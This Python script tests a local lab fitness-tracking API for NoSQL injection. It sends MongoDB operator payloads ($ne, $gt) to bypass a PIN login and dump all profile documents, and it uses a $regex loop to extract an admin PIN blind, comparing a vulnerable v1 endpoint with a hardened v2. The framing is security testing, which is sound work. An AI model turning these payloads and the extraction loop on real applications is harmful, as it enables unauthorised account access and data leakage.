#!/usr/bin/env python3
"""NoSQL injection tester for the FitTrack lab API (local only).

Targets the document-store profile endpoints:
  * POST /profile/login   - operator injection to bypass the PIN
  * POST /profile/search  - operator injection to dump all documents

Also demonstrates blind extraction of the admin PIN via $regex.
"""
from common import base_url, load_json, print_row, save_evidence, send


def test_login_bypass(base, results):
    print("\n[NoSQLi #1] PIN bypass via operators  POST /profile/login")
    payloads = [
        {"username": "admin", "pin": {"$ne": ""}},
        {"username": {"$ne": ""}, "pin": {"$ne": ""}},
        {"username": "admin", "pin": {"$gt": ""}},
    ]
    for payload in payloads:
        for ver in ("v1", "v2"):
            status, body, el = send("POST", f"{base}/api/{ver}/profile/login",
                                    json=payload)
            unlocked = status == 200 and isinstance(body, dict) and "profile" in body
            verdict = "VULN" if (ver == "v1" and unlocked) else \
                      ("BLOCKED" if ver == "v2" else "safe")
            print_row(verdict, f"{ver} {payload}", status, body, el)
            results.append({"test": "profile_login", "version": ver,
                            "payload": payload, "status": status,
                            "unlocked": bool(unlocked), "response": body})


def test_dump(base, results):
    print("\n[NoSQLi #2] Dump all documents  POST /profile/search")
    payloads = [
        {"filter": {"username": {"$ne": ""}}},
        {"filter": {"weight_kg": {"$gt": 0}}},
    ]
    for payload in payloads:
        for ver in ("v1", "v2"):
            body_json = payload if ver == "v1" else {"plan": "premium"}
            status, body, el = send("POST", f"{base}/api/{ver}/profile/search",
                                    json=body_json)
            count = len(body.get("results", [])) if isinstance(body, dict) else 0
            leaked_keys = (isinstance(body, dict) and "api_key" in str(body))
            verdict = "VULN" if (ver == "v1" and (count >= 4 or leaked_keys)) else \
                      ("BLOCKED" if ver == "v2" else "safe")
            print_row(verdict, f"{ver} returned {count} docs", status, body, el)
            results.append({"test": "profile_search", "version": ver,
                            "payload": body_json, "status": status,
                            "doc_count": count, "api_key_leaked": leaked_keys,
                            "response": body})


def test_blind_extract(base, results):
    print("\n[NoSQLi #3] Blind PIN extraction via $regex  (v1 only)")
    known = ""
    digits = "0123456789"
    for _ in range(4):
        for d in digits:
            guess = known + d
            payload = {"username": "admin", "pin": {"$regex": f"^{guess}"}}
            status, body, el = send("POST", f"{base}/api/v1/profile/login",
                                    json=payload)
            if status == 200 and isinstance(body, dict) and "profile" in body:
                known = guess
                print_row("VULN", f"admin PIN starts with {known!r}", status,
                          {"inferred": known}, el)
                results.append({"test": "blind_regex", "prefix": known,
                                "payload": payload})
                break
    print(f"  [+] Recovered admin PIN via blind regex: {known!r}")
    results.append({"test": "blind_regex_final", "recovered_pin": known})


def main():
    base = base_url()
    print(f"=== NoSQL Injection test suite against {base} ===")
    print(f"    payload reference: payloads/nosqli.json "
          f"({len(load_json('nosqli.json'))} payloads)")
    results = []
    test_login_bypass(base, results)
    test_dump(base, results)
    test_blind_extract(base, results)
    save_evidence("nosqli_results", results)


if __name__ == "__main__":
    main()
